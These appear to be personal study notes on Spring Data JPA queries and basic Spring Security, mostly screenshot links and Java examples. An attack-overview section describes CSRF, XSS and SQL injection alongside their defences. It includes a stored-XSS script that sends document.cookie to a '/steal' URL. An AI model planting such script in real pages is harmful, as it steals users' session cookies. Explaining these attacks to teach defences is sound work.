![Screenshot 2025-08-28 101236.png](images/Screenshot%202025-08-28%20101236.png)

![Screenshot 2025-08-28 101159.png](images/Screenshot%202025-08-28%20101159.png)
![Screenshot 2025-08-28 101657.png](images/Screenshot%202025-08-28%20101657.png)

![Screenshot 2025-08-28 101812.png](images/Screenshot%202025-08-28%20101812.png)
![Screenshot 2025-08-28 102218.png](images/Screenshot%202025-08-28%20102218.png)
create products :
![Screenshot 2025-08-28 101945.png](images/Screenshot%202025-08-28%20101945.png)

In DB
![Screenshot 2025-08-28 102035.png](images/Screenshot%202025-08-28%20102035.png)

creating multiple orders :
![Screenshot 2025-08-28 103031.png](images/Screenshot%202025-08-28%20103031.png)
![Screenshot 2025-08-28 103127.png](images/Screenshot%202025-08-28%20103127.png)

In DB :
![Screenshot 2025-08-28 103354.png](images/Screenshot%202025-08-28%20103354.png)



### @ManyToMany Bidirectional :
It is many to many , anyone can be owning and inverse side. 

![Screenshot 2025-08-28 104325.png](images/Screenshot%202025-08-28%20104325.png)
![Screenshot 2025-08-28 104508.png](images/Screenshot%202025-08-28%20104508.png)

![Screenshot 2025-08-28 104039.png](images/Screenshot%202025-08-28%20104039.png)


### Derived Query :
* Automatically generates queries from the methods.
* Need to follow a specific naming conversion.
* Derived query used for GET/REMOVE operation but not for INSERT/UPDATE

   *Insert and Update operation is supported through "save()".*

![Screenshot 2025-08-28 105257.png](images/Screenshot%202025-08-28%20105257.png)

 There is a class PartTree.java here we will see a regex.
 ![Screenshot 2025-08-28 105527.png](images/Screenshot%202025-08-28%20105527.png)
 ![Screenshot 2025-08-28 105702.png](images/Screenshot%202025-08-28%20105702.png)
 
In this repository we are writing one method findUserDetailsByName() with parameter userName .

it will automatically generates query like :
![Screenshot 2025-08-28 110047.png](images/Screenshot%202025-08-28%20110047.png)


Different use cases:
**AND:**
![Screenshot 2025-08-28 110312.png](images/Screenshot%202025-08-28%20110312.png)

**OR:**
![Screenshot 2025-08-28 110403.png](images/Screenshot%202025-08-28%20110403.png)

**Comparison:**
![Screenshot 2025-08-28 110535.png](images/Screenshot%202025-08-28%20110535.png)
 If we open the part.java the here available several enum which we can use and write in the method.
for example:
![Screenshot 2025-08-28 110802.png](images/Screenshot%202025-08-28%20110802.png)

![Screenshot 2025-08-28 110948.png](images/Screenshot%202025-08-28%20110948.png)

**Delete:**
* Need to add @Transactional annotation.
![Screenshot 2025-08-28 111223.png](images/Screenshot%202025-08-28%20111223.png)
![Screenshot 2025-08-28 111328.png](images/Screenshot%202025-08-28%20111328.png)


### Pagination and Shorting in Derived Query:
* JPA provides 2 interface to support Pagination and Shorting :
  1. **Pageable:**
      ![Screenshot 2025-08-28 112314.png](images/Screenshot%202025-08-28%20112314.png)
     
      ![Screenshot 2025-08-28 112508.png](images/Screenshot%202025-08-28%20112508.png)
      ![Screenshot 2025-08-28 112617.png](images/Screenshot%202025-08-28%20112617.png)
      
    If we need more info about pages ,then we can use "Page" as return type.
    ![Screenshot 2025-08-28 112842.png](images/Screenshot%202025-08-28%20112842.png)

    we can use this page and get information:
   ![Screenshot 2025-08-28 113048.png](images/Screenshot%202025-08-28%20113048.png)
    
   ![Screenshot 2025-08-28 113154.png](images/Screenshot%202025-08-28%20113154.png)
   ![Screenshot 2025-08-28 113212.png](images/Screenshot%202025-08-28%20113212.png)

  **Pagination with Sorting :
  ![Screenshot 2025-08-28 113628.png](images/Screenshot%202025-08-28%20113628.png)
  ![Screenshot 2025-08-28 113832.png](images/Screenshot%202025-08-28%20113832.png)
  ![Screenshot 2025-08-28 113856.png](images/Screenshot%202025-08-28%20113856.png)

  **Only Sorting:**
   ![Screenshot 2025-08-28 114031.png](images/Screenshot%202025-08-28%20114031.png)
   ![Screenshot 2025-08-28 114112.png](images/Screenshot%202025-08-28%20114112.png)
  
   ![Screenshot 2025-08-28 114129.png](images/Screenshot%202025-08-28%20114129.png)
   ![Screenshot 2025-08-28 114141.png](images/Screenshot%202025-08-28%20114141.png)
   
    * Sort.by accepts multiple fields.
    * when multiple fields provided,sorting applied in order.
    * first it sort by first field and if there are duplicate then other field is used and so on.
   
    ![Screenshot 2025-08-28 114533.png](images/Screenshot%202025-08-28%20114533.png)
    ![Screenshot 2025-08-28 114551.png](images/Screenshot%202025-08-28%20114551.png)

  if we need different sorting and order for different fields
   ![Screenshot 2025-08-28 114814.png](images/Screenshot%202025-08-28%20114814.png)


**<u>Queries which are little complex and can't be handled via derived Query , we can use:</u>**

   **JPQL**
   * Java Persistence Query Language.
   * Similar to sql but works on entity object instead of direct database.
     * Its database independent 
     * Works with entity name and fields and not with table column names.
     
      Syntax:
   ![Screenshot 2025-08-28 115925.png](images/Screenshot%202025-08-28%20115925.png)

   **JPQL query with JOIN:**
   * OneToOne :
      ![Screenshot 2025-08-28 120144.png](images/Screenshot%202025-08-28%20120144.png)
      ![Screenshot 2025-08-28 120457.png](images/Screenshot%202025-08-28%20120457.png)     
      ![Screenshot 2025-08-28 120519.png](images/Screenshot%202025-08-28%20120519.png)
   
   * OneToMany :
      ![Screenshot 2025-08-28 120815.png](images/Screenshot%202025-08-28%20120815.png)
      ![Screenshot 2025-08-28 120950.png](images/Screenshot%202025-08-28%20120950.png)
        
       This query have **N+1 problem**.
   
**N+1 Problem and its Solution:**

*Problem:*

* Say, 1 User can have Many Addresses.
* And our Query is such that, it can fetch more than 1 Users. Then this problem can occur.

* So, say we have 'N' Users. Then below queries will be hit by JPA:

    * 1 query to fetch all the USERS.

    * For each User it will fetch ADDRESSES, so for N users, it will fetch N times.

* So total number of query hit: N+1.

* So we need to find the way, so that only 1 QUERY is hit instead of N+1.


**how to solve this, N+1 problem ?

solution 1. using JOIN FETCH(JPQL)
    ![Screenshot 2025-08-28 122434.png](images/Screenshot%202025-08-28%20122434.png)
    ![Screenshot 2025-08-28 122625.png](images/Screenshot%202025-08-28%20122625.png)

solution 2. using @BatchSize(size=10)
* It won't make only 1 query ,but it will reduce it ,as it will divide it into batches.
![Screenshot 2025-08-28 122928.png](images/Screenshot%202025-08-28%20122928.png)

solution 2. using @EntityGraph(attributePath="userAddressList")
 * Used over method (helpful in derived methods)
 * Tell JPA to fetch all the entries of UserAddress along with user details.
![Screenshot 2025-08-28 123424.png](images/Screenshot%202025-08-28%20123424.png)


**How to join many tables?
 * Its almost same as SQL only.
 * Say,we have 
    * Table A has one-to-many relationship with Table B
    * Table B has one-to-many relationship with Table C
     ![Screenshot 2025-08-28 123901.png](images/Screenshot%202025-08-28%20123901.png)




**@Modifying Annotation**
* when @Query annotation used , by default JPA expects SELECT query.
* if we try to use "DELETE" or "INSERT" or "UPDATE" query with @Query,JPA will throw error,that:
 ![Screenshot 2025-08-28 124212.png](images/Screenshot%202025-08-28%20124212.png)
* @Modifying annotation is tell to JPA that ,expect either "DELETE" or "INSERT" or "UPDATE" query with @Query.
* Since we are trying to update the DB , we also need to use @Transactional annotation.
 ![Screenshot 2025-08-28 124517.png](images/Screenshot%202025-08-28%20124517.png)

**Understanding usages of Flush and Clear:**
* As we know,Flush just pushed the persistence context changes to DB but hold the values in persistence context.
* Clear ,purge the persistence context and required fresh DB call.
 
![Screenshot 2025-08-28 124911.png](images/Screenshot%202025-08-28%20124911.png)
![Screenshot 2025-08-28 124922.png](images/Screenshot%202025-08-28%20124922.png)
![Screenshot 2025-08-28 125017.png](images/Screenshot%202025-08-28%20125017.png)
![Screenshot 2025-08-28 125209.png](images/Screenshot%202025-08-28%20125209.png)

**Now using Flush and Clear**
![Screenshot 2025-08-28 125523.png](images/Screenshot%202025-08-28%20125523.png)

![Screenshot 2025-08-28 125544.png](images/Screenshot%202025-08-28%20125544.png)

**@NamedQuery annotation:**
we can name our query so that we can reuse it.
![Screenshot 2025-08-28 125858.png](images/Screenshot%202025-08-28%20125858.png)

![Screenshot 2025-08-28 125928.png](images/Screenshot%202025-08-28%20125928.png)



### Native Query:

  * Plain SQL queries.

  * Directly interact with Database, thus if in future DB changes, code changes also required.

  * No caching, lazy loading or entity life cycle management happens.

When to use over JPQL:

   * More complex queries, including database specific features like JSONB etc.

   * Need to fetch non-entity results like Count(*) or joins table without any entity relationship.
   * As in JPQL, we can only fetch entity fields and do join if entities have relationship between them.

   * Query efficiency like Bulk operations. As JPQL also keeps Persistence context updated so it's a little slower than Native, which directly works on DB.

![Screenshot 2025-08-28 130613.png](images/Screenshot%202025-08-28%20130613.png)

when all the fields(*) of the table returned by Native Query,JPA internally does the mapping between Db column name and Entity fields.
![Screenshot 2025-08-28 130948.png](images/Screenshot%202025-08-28%20130948.png)

But when Native Query returned partial fields,then JPA don't map it to Entity by default.
![Screenshot 2025-08-28 131118.png](images/Screenshot%202025-08-28%20131118.png)
![Screenshot 2025-08-28 131151.png](images/Screenshot%202025-08-28%20131151.png)
![Screenshot 2025-08-28 131231.png](images/Screenshot%202025-08-28%20131231.png)

We need to manually tell JPA,how to add to do the mapping.

1st: Using @sqlResultSetMapping and @NamedNativeQuery annotation.
![Screenshot 2025-08-28 131504.png](images/Screenshot%202025-08-28%20131504.png)
![Screenshot 2025-08-28 131534.png](images/Screenshot%202025-08-28%20131534.png)
![Screenshot 2025-08-28 131757.png](images/Screenshot%202025-08-28%20131757.png)
![Screenshot 2025-08-28 131729.png](images/Screenshot%202025-08-28%20131729.png)

2nd : with manual mapping.
![Screenshot 2025-08-28 132212.png](images/Screenshot%202025-08-28%20132212.png)
![Screenshot 2025-08-28 132233.png](images/Screenshot%202025-08-28%20132233.png)

### Dynamic Native Query: 
![Screenshot 2025-08-28 132832.png](images/Screenshot%202025-08-28%20132832.png)
![Screenshot 2025-08-28 133050.png](images/Screenshot%202025-08-28%20133050.png)

**Pagination and Sorting in Native Sql:**
1st way: 
![Screenshot 2025-08-28 133442.png](images/Screenshot%202025-08-28%20133442.png)
![Screenshot 2025-08-28 133544.png](images/Screenshot%202025-08-28%20133544.png)

2nd way :
![Screenshot 2025-08-28 133654.png](images/Screenshot%202025-08-28%20133654.png)
![Screenshot 2025-08-28 133745.png](images/Screenshot%202025-08-28%20133745.png)


### Criteria API:
Native Sql queries support dynamic buildind,but they are database-dependent leverage JPA abstraction.

that why JPA Criteria API exists , it allows you to build dynamic ,type-safe queies without writing raw sql.

lets understand hierarchy:
![Screenshot 2025-08-28 134437.png](images/Screenshot%202025-08-28%20134437.png)
![Screenshot 2025-08-28 134644.png](images/Screenshot%202025-08-28%20134644.png)
![Screenshot 2025-08-28 134739.png](images/Screenshot%202025-08-28%20134739.png)
![Screenshot 2025-08-28 134829.png](images/Screenshot%202025-08-28%20134829.png)
![Screenshot 2025-08-28 134844.png](images/Screenshot%202025-08-28%20134844.png)
![Screenshot 2025-08-28 135258.png](images/Screenshot%202025-08-28%20135258.png)
![Screenshot 2025-08-28 135321.png](images/Screenshot%202025-08-28%20135321.png)


![Screenshot 2025-08-28 135354.png](images/Screenshot%202025-08-28%20135354.png)
![Screenshot 2025-08-28 135448.png](images/Screenshot%202025-08-28%20135448.png)
![Screenshot 2025-08-28 135518.png](images/Screenshot%202025-08-28%20135518.png)
![Screenshot 2025-08-28 135542.png](images/Screenshot%202025-08-28%20135542.png)


![Screenshot 2025-08-28 135605.png](images/Screenshot%202025-08-28%20135605.png)
![Screenshot 2025-08-28 135711.png](images/Screenshot%202025-08-28%20135711.png)


### JPA Specification API:

* What is JPA Specification API?

   * JPA Specification is a powerful way to create dynamic queries in Spring Data JPA.

   * Instead of writing many different methods in your repository (like findByName, findByAge, findByStatus), you can build queries at runtime using the Criteria API + Specification.

   * It helps when you have complex filtering/search requirements.

* Key Concepts

   * Specification Interface

       * Part of Spring Data JPA (org.springframework.data.jpa.domain.Specification).

       * It allows you to define queries using toPredicate() method.

   * Predicate

       * A condition (like where name = 'John' and age > 20).

       * Built using JPA’s CriteriaBuilder.

   * Chaining

       * You can combine multiple specifications using .and(), .or().

Example

Step 1: Entity
````java
@Entity
public class User {
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    private String name;
    private Integer age;
    private String city;
}
````

Step 2: Repository
````java
public interface UserRepository extends JpaRepository<User, Long>, JpaSpecificationExecutor<User> {
}
````

Step 3: Specification Example
```java
public class UserSpecification {

    public static Specification<User> hasName(String name) {
        return (root, query, cb) -> cb.equal(root.get("name"), name);
    }

    public static Specification<User> ageGreaterThan(int age) {
        return (root, query, cb) -> cb.greaterThan(root.get("age"), age);
    }

    public static Specification<User> livesInCity(String city) {
        return (root, query, cb) -> cb.equal(root.get("city"), city);
    }
}
```

Step 4: Using Specifications in Service
```java
@Service
public class UserService {

    @Autowired
    private UserRepository userRepository;

    public List<User> searchUsers(String name, Integer age, String city) {
        Specification<User> spec = Specification.where(null);

        if (name != null) {
            spec = spec.and(UserSpecification.hasName(name));
        }
        if (age != null) {
            spec = spec.and(UserSpecification.ageGreaterThan(age));
        }
        if (city != null) {
            spec = spec.and(UserSpecification.livesInCity(city));
        }

        return userRepository.findAll(spec);
    }
}
```

Example Query
```java
List<User> results = userService.searchUsers("John", 25, "Delhi");
```
This builds a dynamic SQL query under the hood:
````java
SELECT * FROM user 
WHERE name = 'John' AND age > 25 AND city = 'Delhi';
````


* Advantages

   * No need to write many repository methods.

   * Build dynamic & reusable queries.

   * Works well for complex search APIs (like filters in e-commerce).

**<u>Problems with Criteria API which solves by Specification API</u>**

**Problem 1: Too much boilerplate code**

With Criteria API, even a simple query needs a lot of lines.

Example with Criteria API

 * Find all active users:

```java
CriteriaBuilder cb = entityManager.getCriteriaBuilder();
CriteriaQuery<User> query = cb.createQuery(User.class);
Root<User> root = query.from(User.class);

Predicate activePredicate = cb.equal(root.get("active"), true);
query.where(activePredicate);

List<User> result = entityManager.createQuery(query).getResultList();
```


  Even for one condition, it’s 5–6 lines.

 Solution with Specification API

````java
public static Specification<User> isActive() {
return (root, query, cb) -> cb.equal(root.get("active"), true);
}

// Usage
List<User> result = userRepository.findAll(UserSpecification.isActive());
````


   Cleaner and less code.

**Problem 2: Code duplication**

  * If we need the same condition (e.g., "isActive") in multiple queries, we must rewrite it each time with Criteria API.

Example with Criteria API

Query 1: Find all active users
Query 2: Find all active users with role “ADMIN”

```java
// Query 1
Predicate active = cb.equal(root.get("active"), true);

// Query 2
Predicate active = cb.equal(root.get("active"), true); // repeated
Predicate role = cb.equal(root.get("role"), "ADMIN");
query.where(cb.and(active, role));

```

  Active condition is repeated everywhere.

Solution with Specification API
```java
public static Specification<User> isActive() {
return (root, query, cb) -> cb.equal(root.get("active"), true);
}

public static Specification<User> hasRole(String role) {
return (root, query, cb) -> cb.equal(root.get("role"), role);
}

// Usage
List<User> result = userRepository.findAll(
Specification.where(UserSpecification.isActive())
.and(UserSpecification.hasRole("ADMIN"))
);
```


  isActive() is reusable → no duplication.

**Problem 3: Hard to maintain**

When business logic changes, we must update the same condition in multiple places in Criteria API.

Example

Let’s say earlier, active user = active = true.
Later, the business says: active user = active = true AND deleted = false.

With Criteria API:
we must change in all queries where active = true was used.

* Solution with Specification API

Change only inside the isActive() method:
````java
  public static Specification<User> isActive() {
    return (root, query, cb) -> cb.and(
            cb.equal(root.get("active"), true),
            cb.equal(root.get("deleted"), false)
    );
}
````



  Now all queries using isActive() will automatically follow the new logic.

**Problem 4: Complex queries become messy**

When we have multiple conditions (name, age, role, active), Criteria API code looks very ugly.

Example with Criteria API

```java
      Predicate active = cb.equal(root.get("active"), true);
      Predicate name = cb.like(root.get("name"), "%John%");
      Predicate age = cb.greaterThan(root.get("age"), 25);
      Predicate role = cb.equal(root.get("role"), "ADMIN");
      query.where(cb.and(active, name, age, role));
```


* **Hard to read and maintain.**

   Solution with Specification API
   ```java
    List<User> result = userRepository.findAll(
   Specification.where(UserSpecification.isActive())
  .and(UserSpecification.hasName("John"))
  .and(UserSpecification.ageGreaterThan(25))
  .and(UserSpecification.hasRole("ADMIN"))
   );
   ```


 Reads almost like English → easy to understand.
 



# <center><u>Spring Security </u>:</center>

Before we start spring security ,lets understand what are some common attacks:

**<u>1. CSRF(cross-site request forgery)</u>:**
* User is already authenticated to a site.
* CSRF attack tricks a browser into making unwanted request to a site where user is already authenticated.
* Application where state and session is managed.

In below demo , made authentication mandatory for all endpoints but also using session(stateful) based authentication.

![Screenshot 2025-08-28 165618.png](images/Screenshot%202025-08-28%20165618.png)
 
step 1. make user authenticated on a server.
![Screenshot 2025-08-28 165721.png](images/Screenshot%202025-08-28%20165721.png)
when we try to login then get a session is return in the cookie and the same session is maintained by server also.
![Screenshot 2025-08-28 165826.png](images/Screenshot%202025-08-28%20165826.png)

step 2. send some malicious link to this user ,who is authenticated.
![Screenshot 2025-08-28 170424.png](images/Screenshot%202025-08-28%20170424.png)
As soon as user clicked on "claim my Money" button , an unwanted operation is executed and browser appends the Cookies session too.
as we can see in below image that when click this button the unwanted operation is done and the 5100$ transferred and session added.
![Screenshot 2025-08-28 170659.png](images/Screenshot%202025-08-28%20170659.png)


How to get protected from CSRF attack:
* BY using CSRF token,this ensures that request originates from the legitimate source.As authenticate forms or websites only append the CSRF token in the request . Which server can used to validate with the token created at the time of HTTP Session creation.


**<u>2. XSS(cross-site scripting)</u>:**
* It allows attacker to put malicious script into web page viewed by other users.
* Like comments section page
* Commonly user for stealing the session of deform the website.

For demo purpose ,we are creating:
* GET "/xss" endpoint, which loads all the comments. It returns "xss", since it’s a controller class (not RestController) so, by default it will try to look for "xss.html" file and try to render it.

* POST "/comment" endpoint, which is not sanitizing any user input and simply stores this comment (say in DB) and then displays it during GET call.

  So, if attacker put malicious script using this POST request, then during every GET call, this script will run for all the users who will make a call.
![Screenshot 2025-08-28 171824.png](images/Screenshot%202025-08-28%20171824.png)
![Screenshot 2025-08-28 172024.png](images/Screenshot%202025-08-28%20172024.png)

Now , if we insert "<script>alert("XSS Attack")</script>" and click submit ,this script will get stored say in DB , and when GET api is invoked, it fetched this malicious comments from DB and returned in response and browser executed it.

![Screenshot 2025-08-28 172406.png](images/Screenshot%202025-08-28%20172406.png)

Now assume, what if I added:

```java
script>
    fetch('http://localhost:8080/steal?cookie=' + document.cookie);
</script>
```
Then any user, loads this comment section page, that’s user Cookie will be sent to attacker url.
And this cookie only holds JSESSIONID, which attacker can use it to perform unwanted operations on their active sessions.

How to get protected from XSS attack:
* By proper escaping user input(converting special character like <to&lt;)
* By properly validating data before rendering.


**<u>3. CORS(cross-origin resource sharing)</u>:**
* It is not an attack but more of a security feature that restrict web pages from making request to different origin , unless allowed by the server.
   
   Different origin = protocol + domain + port
  
   for example :
   client: https://localhost:8080

   server: http://localhost:8080

   Different protocol , so its considered as different origin and by default id client tries to call the server ,CORS will block this:
    SERVER has to allow the request from "https://localhost:8080"
  
   Similarly:
  client: https://localhost:9090

  server: http://localhost:8080
  
  so whenever there is  a call between different origin , server has to allow:
  * by setting "Access-Control-Allow-origin" and other header to allow the cross-origin request.
  ![Screenshot 2025-08-28 174015.png](images/Screenshot%202025-08-28%20174015.png)


**<u>4. SQL Injection</u>:**
* In this attack , manipulates SQL query by inserting malicious input into the user field.
![Screenshot 2025-08-28 174250.png](images/Screenshot%202025-08-28%20174250.png)
![Screenshot 2025-08-28 174337.png](images/Screenshot%202025-08-28%20174337.png)

How to get protected from SQL Injection attack :
* by parameterised query
![Screenshot 2025-08-28 174515.png](images/Screenshot%202025-08-28%20174515.png)


And we need to protect our resources from these attack , and for that we need proper:
* Authentication: Verify who we are .
* Authorization: checks what we are allowed to do.

## <u>Architecture of spring boot security </u>:

![Screenshot 2025-08-28 175425.png](images/Screenshot%202025-08-28%20175425.png)

![spring security Architecture.png](images/spring%20security%20Architecture.png)

if spring boot project is already present , add below dependencies :
![Screenshot 2025-08-28 183008.png](images/Screenshot%202025-08-28%20183008.png)

first dependency provides core feature like:
* Authentication
* Authorization
* security filters etc.

second dependency , Enable persistence session management using relational DB.

![Screenshot 2025-08-28 183317.png](images/Screenshot%202025-08-28%20183317.png)

And if we want to persist the session in relational DB,then we need to add below dependency in pom.xml .
![Screenshot 2025-08-28 183504.png](images/Screenshot%202025-08-28%20183504.png)


## <u>User Creation:</u>

Before we proceed with User Authentication and Authorization methods, we need to see , user creation process because that's the first step.
Authentication and Authorization of user will happen only after user is created.

lets see,what will happen when we add below security dependency ,starts the server.
![Screenshot 2025-08-28 184406.png](images/Screenshot%202025-08-28%20184406.png)
![Screenshot 2025-08-28 184438.png](images/Screenshot%202025-08-28%20184438.png)

So,what exactly happened here?
* During server startup,user is created automatically with the default username:"user"
* Random password is generated for testing.
* Each time,server us restarted , new randm password will get generated.

![Screenshot 2025-08-28 184819.png](images/Screenshot%202025-08-28%20184819.png)
![Screenshot 2025-08-28 185303.png](images/Screenshot%202025-08-28%20185303.png)
![Screenshot 2025-08-28 185413.png](images/Screenshot%202025-08-28%20185413.png)


**How we can control the user creation logic ?**
 
1st: Using application.properties

(*not recommended, only for developers and testing*)
![Screenshot 2025-08-28 185825.png](images/Screenshot%202025-08-28%20185825.png)
![Screenshot 2025-08-28 185907.png](images/Screenshot%202025-08-28%20185907.png)
    
2nd: By creating custom **InMemoryUserDetailsManager** Bean
  (*not recommended, only for developers and testing*)
     
   UserDetailsService --> UserDetailsManager --> InMemoryUserDetailsManager

![Screenshot 2025-08-28 190902.png](images/Screenshot%202025-08-28%20190902.png)

why we are appending {noop} here ?
  noop means the password have no encoding and no hashing applied.
  

The default , formate for storing the password is :*{id}encodedpassword*
{id} can be either:
* {noop}
* {bcrypt}
* {sha256} , etc.


--During User password storing step, if we want to store user password without any encoding or hashing, then we store "{noop}plain_password"

-- Now, during authentication process:
- 1st, it will fetch the user password from inMemory.
- 2nd, it goes for comparing logic, inMemory password and password provided for authentication.
- 3rd, it will take out the {noop} or {bcrypt} etc. from inMemory password.
- 4th, Then if its {noop}, it will directly compare the remaining inMemory password and provided password for authentication.
- 5th, if say its {bcrypt}, it first do hashing of provided password using BCryptPasswordEncoder and then match it with remaining inMemory Password.

![Screenshot 2025-08-28 191857.png](images/Screenshot%202025-08-28%20191857.png)

if we want to store the hashed password (hashes using bcrypt algorithm)
![Screenshot 2025-08-28 192034.png](images/Screenshot%202025-08-28%20192034.png)

  InMemory , password is stored as :{bcrypt}hashed_password and during authentication , we are  providing "my_password_1"
  
But still i am able to successfully authenticate because of DelegationPasswordEncoder ,it first checks the format of stored password {id}i.e. {bcrypt} , so it passes the incoming password to BcryptPasswordEncoder, and after hashing ,it has done the matching. 
![Screenshot 2025-08-28 192845.png](images/Screenshot%202025-08-28%20192845.png)

If, we don't want to store {bcrypt} or any other hashing algo {id} in front of password, then we can define which PasswordEncoder to use.

Now, since we are always using 1 encoding/hashing algorithm, and control will not goes to "DelegationPasswordEncoder", and it will directly goes to specific Password Encoder, so now no need to put {id} in front of password.
![Screenshot 2025-08-28 193053.png](images/Screenshot%202025-08-28%20193053.png)



3rd: Storing UserName and Password (after hashed) in DB.
*(recommended for production)*

![Screenshot 2025-08-28 193451.png](images/Screenshot%202025-08-28%20193451.png)
![Screenshot 2025-08-28 193517.png](images/Screenshot%202025-08-28%20193517.png)
![Screenshot 2025-08-28 193945.png](images/Screenshot%202025-08-28%20193945.png)

![Screenshot 2025-08-28 194329.png](images/Screenshot%202025-08-28%20194329.png)
![Screenshot 2025-08-28 194611.png](images/Screenshot%202025-08-28%20194611.png)
![Screenshot 2025-08-28 194855.png](images/Screenshot%202025-08-28%20194855.png)

Now , by default in spring boot security ,all the endpoints are Authenticated, means we have to authenticate ourself by either username/password or JWT etc. To access any api , so how we will access "/auth/register" API,which is just a first step to create user.

 we have to relax the authentication for this api and its industry standard.

![Screenshot 2025-08-28 195436.png](images/Screenshot%202025-08-28%20195436.png) 
![Screenshot 2025-08-28 195615.png](images/Screenshot%202025-08-28%20195615.png)
![Screenshot 2025-08-28 195627.png](images/Screenshot%202025-08-28%20195627.png)
